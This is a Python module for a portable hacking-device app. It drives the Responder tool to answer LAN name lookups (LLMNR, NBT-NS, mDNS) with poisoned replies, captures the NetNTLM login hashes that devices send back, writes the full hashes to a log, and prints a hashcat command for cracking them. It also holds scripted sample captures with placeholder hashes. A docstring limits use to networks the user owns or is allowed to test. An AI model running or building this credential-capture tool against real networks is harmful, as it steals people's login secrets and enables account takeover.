#!/usr/bin/env python3
"""UI-free Responder driver: answer LAN name lookups and collect the login
hashes devices hand over when they try to authenticate to "them".

Windows (and some other) devices ask the network "who is \\\\fileserver?" over
LLMNR, NBT-NS or mDNS whenever plain DNS comes up empty. Responder answers
"that's me" to every such query on an interface, so the asking device goes on
to log in, and in doing so hands over a NetNTLM hash: not its password, but
something a password can be guessed back from offline. That's the whole tool.

No drawing here; main.py (the screens) and cli.py (the JSON CLI) both import
this module. The real work shells out to `responder` (straight, or via
`gh0st kali` if that's where it lives), never imported.

FAKE / CP0_REAL gate (same pattern as scan.py / sentry.py):
  * On the device (not headless, or CP0_REAL=1) Listener.start() runs the real
    responder and parses its stdout as it arrives.
  * Headless with no CP0_REAL (a computer, cp0-preview, selftest) plays back a
    short scripted sample of responder-shaped lines, so every screen renders
    with no root, no tool and no network. Force the sample anywhere with
    CP0_FAKE=1.
Importing or previewing never starts responder and never touches a socket.

Responder is active: it answers queries other devices send, so other devices
act on what it says. Only run it on a network you own or are allowed to test.
"""
import os
import re
import shutil
import subprocess
import sys  # noqa: F401  (kept for parity with the sibling apps' __main__ path dance)
import threading
import time

try:
    import cp0
    HEADLESS = bool(cp0.HEADLESS)
except Exception:  # noqa: BLE001
    HEADLESS = os.environ.get("CP0_HEADLESS") == "1"

# Where catch keeps its own copy of what responder printed, one file per run,
# so the log path shown on screen is always real even though Responder's own
# install-specific log directory isn't. The full hash text lands here too
# (that's what the crack hint points at); the screen itself never shows it.
LOG_DIR = os.path.expanduser("~/.local/share/catch")

# hashcat mode numbers for the "how to crack this" note.
HASHCAT_MODE = {"NetNTLMv1": 5500, "NetNTLMv2": 5600, "NetNTLM": 5500}


# ---------------------------------------------------------------- fake gate
def _fake():
    if os.environ.get("CP0_FAKE") == "1":
        return True
    if HEADLESS and os.environ.get("CP0_REAL") != "1":
        return True
    return False


FAKE = _fake()


def mode():
    """'sample' when serving the scripted playback, 'real' when driving responder."""
    return "sample" if FAKE else "real"


# ---------------------------------------------------------------- interface
def _default_route_iface():
    """The interface carrying the default route, or None. Used when CATCH_IFACE
    is left at 'auto'; never raises."""
    try:
        out = subprocess.run(["ip", "route", "show", "default"],
                             capture_output=True, text=True, timeout=3).stdout
        m = re.search(r"\bdev\s+(\S+)", out)
        return m.group(1) if m else None
    except Exception:  # noqa: BLE001
        return None


def iface():
    """The interface to listen on: CATCH_IFACE if set to something other than
    'auto', else the default-route interface, else None (and the listening
    screen says which setting to set rather than guessing)."""
    try:
        val = cp0.setting("CATCH_IFACE", "auto")
    except NameError:
        val = os.environ.get("CP0_CATCH_IFACE", "auto")
    if val and val != "auto":
        return val
    if FAKE:
        return "wlan0"
    return _default_route_iface()


def have(tool="responder"):
    """True if `tool` is runnable on this box, directly or via the Kali box."""
    return shutil.which(tool) is not None or shutil.which("gh0st") is not None


def _responder_cmd(ifname):
    """argv to run responder -I <ifname>: prefer it on PATH (as root, since it
    binds low ports), else the Kali container. None if neither is available."""
    if shutil.which("responder"):
        return ["sudo", "-n", "responder", "-I", ifname]
    if shutil.which("gh0st"):
        return ["gh0st", "kali", "--", "responder", "-I", ifname]
    return None


# ---------------------------------------------------------------- parsing (pure)
# Responder prints each capture across a few lines, tagged by protocol, e.g.:
#   [SMB] NTLMv2-SSP Client   : 192.168.1.52
#   [SMB] NTLMv2-SSP Username : CORP\jsmith
#   [SMB] NTLMv2-SSP Hash     : jsmith::CORP:1122...:aabb...:0101...
# and separately logs every poisoned reply:
#   [*] [LLMNR] Poisoned answer sent to 192.168.1.52 for name fileserver
_LINE_RE = re.compile(r"^\[(\w+)\]\s+([^:]+?)\s*:\s*(.*)$")
_POISON_RE = re.compile(r"Poisoned answer sent to (\S+) for name (\S+)", re.IGNORECASE)


def hashtype_from_field(field):
    """'NTLMv2-SSP Hash' -> 'NetNTLMv2' etc; the label hashcat and friends use."""
    f = field.lower()
    if "ntlmv2" in f:
        return "NetNTLMv2"
    if "ntlmv1" in f:
        return "NetNTLMv1"
    if "ntlm" in f:
        return "NetNTLM"
    return "hash"


def parse_responder_line(line):
    """One `[PROTO] Field : value` line -> (proto, field, value), or None."""
    m = _LINE_RE.match(line.strip())
    if not m:
        return None
    proto, field, value = m.groups()
    return proto.upper(), field.strip(), value.strip()


def is_poison_line(line):
    return "poisoned answer sent" in line.lower()


def parse_poison(line):
    """A 'Poisoned answer sent to IP for name NAME' line -> {ip, name}, or None."""
    m = _POISON_RE.search(line)
    if not m:
        return None
    return {"ip": m.group(1), "name": m.group(2).rstrip(".")}


def feed_line(pending, line):
    """Stateful parse of one responder stdout line. `pending` is a dict, keyed
    by protocol, holding the capture being assembled across its Client /
    Username / Hash lines; feed_line mutates it in place. Returns a finished
    {proto, ip, account, domain, hashtype} dict on the line that completes one
    (the Hash line), else None. Never raises on odd input."""
    parsed = parse_responder_line(line)
    if not parsed:
        return None
    proto, field, value = parsed
    low = field.lower()
    # Responder's field names are prefixed with the auth variant, e.g.
    # "NTLMv2-SSP Client" / "NTLM Hash", so match on the suffix, not the
    # whole string.
    if low.endswith("client"):
        pending[proto] = {"proto": proto, "ip": value}
        return None
    rec = pending.get(proto)
    if rec is None:
        return None
    if low.endswith("username"):
        if "\\" in value:
            domain, _, user = value.partition("\\")
        else:
            domain, user = "", value
        rec["domain"], rec["account"] = domain, (user or value)
        return None
    if "hash" in low:
        rec["hashtype"] = hashtype_from_field(field)
        rec.setdefault("domain", "")
        rec.setdefault("account", "?")
        done = dict(rec)
        pending.pop(proto, None)
        return done
    return None


# ---------------------------------------------------------------- crack hint
def crack_hint(cap, log_path):
    """A short, plain 'how to crack this' note for the detail screen. Points at
    the log catch wrote and at hashcat / the recover and handshake apps.
    Never prints the hash itself."""
    ht = cap.get("hashtype", "hash")
    hmode = HASHCAT_MODE.get(ht, 5600)
    name = os.path.basename(log_path) if log_path else "the responder log"
    return [
        "%s is cracked offline, never on this device." % ht,
        "",
        "the full hash is in the log catch wrote,",
        name + ".",
        "",
        "hashcat -m %d <log> <wordlist>" % hmode,
        "",
        "or point the recover or handshake app at",
        "that log for a guided crack.",
    ]


# ---------------------------------------------------------------- screen-flow model
# The flow as a pure, headless-testable model so main.py and the selftest
# share one source of truth for the transitions.
_FLOW = {
    ("idle", "start"): "confirm",
    ("confirm", "confirm"): "listening",
    ("confirm", "cancel"): "idle",
    ("listening", "open"): "detail",
    ("listening", "stop"): "idle",
    ("detail", "back"): "listening",
}


def next_screen(screen, event):
    """Next screen for (screen, event); unchanged screen for an unknown pair."""
    return _FLOW.get((screen, event), screen)


# ---------------------------------------------------------------- sample playback
# A short scripted run of responder-shaped lines: two poisoned replies, then a
# captured SMB hash, another poisoned reply, then a captured HTTP hash. Enough
# shape for the tally, the raw view and the detail screen to all have
# something real-looking to show with no tool and no network.
_FAKE_SCRIPT = (
    (0.6, "[*] [LLMNR] Poisoned answer sent to 192.168.1.52 for name fileserver"),
    (1.2, "[*] [NBT-NS] Poisoned answer sent to 192.168.1.61 for name WORKGROUP"),
    (0.8, "[SMB] NTLMv2-SSP Client   : 192.168.1.52"),
    (0.3, "[SMB] NTLMv2-SSP Username : CORP\\jsmith"),
    (0.3, "[SMB] NTLMv2-SSP Hash     : jsmith::CORP:1122334455667788:"
          "aabbccddeeff00112233445566778899:010100000000000080f3a1b2c3d4e5f6"),
    (1.4, "[*] [MDNS] Poisoned answer sent to 192.168.1.73 for name printer.local"),
    (0.9, "[HTTP] NTLMv2-SSP Client   : 192.168.1.80"),
    (0.3, "[HTTP] NTLMv2-SSP Username : LAPTOP-9\\guest"),
    (0.3, "[HTTP] NTLMv2-SSP Hash     : guest::LAPTOP-9:1234567890abcdef:"
          "ffeeddccbbaa99887766554433221100:0101000000000000aabbccddeeff001"),
    (2.0, "[*] [LLMNR] Poisoned answer sent to 192.168.1.90 for name nas"),
)


# ---------------------------------------------------------------- listener
class Listener:
    """Runs responder (or plays back the sample script), parses its output as
    it arrives, and keeps a running tally: captures (account + host + hash
    type, never the hash itself) and a count of poisoned replies sent. Mirrors
    everything responder prints to a log file under LOG_DIR so the detail
    screen's crack hint points at something real."""

    def __init__(self):
        self.ifname = None
        self.captures = []
        self.answers = 0
        self.raw = []
        self.error = None
        self.log_path = None
        self._lock = threading.Lock()
        self._proc = None
        self._logf = None
        self._stop = True
        self._pending = {}

    def start(self, ifname):
        self.ifname = ifname
        self.captures, self.answers, self.raw = [], 0, []
        self.error = None
        self._pending = {}
        self._stop = False
        try:
            os.makedirs(LOG_DIR, exist_ok=True)
            ts = time.strftime("%Y%m%d-%H%M%S")
            tag = ifname or "sample"
            self.log_path = os.path.join(LOG_DIR, "responder-%s-%s.log" % (tag, ts))
            self._logf = open(self.log_path, "w")
        except OSError:
            self._logf = None
        if FAKE:
            threading.Thread(target=self._fake_loop, daemon=True).start()
            return
        if not ifname:
            self.error = "no interface: set CATCH_IFACE"
            return
        argv = _responder_cmd(ifname)
        if argv is None:
            self.error = "responder not installed"
            return
        try:
            self._proc = subprocess.Popen(argv, stdout=subprocess.PIPE,
                                          stderr=subprocess.STDOUT, text=True, bufsize=1)
        except FileNotFoundError:
            self.error = "responder not found"
            return
        threading.Thread(target=self._reader, daemon=True).start()

    def running(self):
        if FAKE:
            return not self._stop
        return self._proc is not None and self._proc.poll() is None

    def _ingest(self, line):
        if self._logf is not None:
            try:
                self._logf.write(line + "\n")
                self._logf.flush()
            except OSError:
                pass
        cap = feed_line(self._pending, line)
        with self._lock:
            self.raw.append(line)
            if len(self.raw) > 300:
                self.raw.pop(0)
            if cap:
                self.captures.append(cap)
            elif is_poison_line(line):
                self.answers += 1

    def _reader(self):
        try:
            for line in self._proc.stdout:
                if self._stop:
                    break
                self._ingest(line.rstrip("\n"))
        except Exception:  # noqa: BLE001
            pass

    def _fake_loop(self):
        i = 0
        while not self._stop:
            delay, line = _FAKE_SCRIPT[i % len(_FAKE_SCRIPT)]
            time.sleep(delay)
            if self._stop:
                break
            self._ingest(line)
            i += 1

    def status(self):
        with self._lock:
            return {"running": self.running(), "iface": self.ifname,
                    "captures": list(self.captures), "answers": self.answers,
                    "raw": list(self.raw), "error": self.error,
                    "log_path": self.log_path}

    def stop(self):
        self._stop = True
        if self._proc is not None and self._proc.poll() is None:
            try:
                self._proc.terminate()
            except Exception:  # noqa: BLE001
                pass
        self._proc = None
        if self._logf is not None:
            try:
                self._logf.close()
            except OSError:
                pass
            self._logf = None


if __name__ == "__main__":          # headless self-check (plays the sample)
    os.environ.setdefault("CP0_FAKE", "1")
    FAKE = True
    L = Listener()
    L.start("wlan0")
    for _ in range(8):
        time.sleep(1)
        st = L.status()
        print("answers=%d captures=%d" % (st["answers"], len(st["captures"])))
    L.stop()
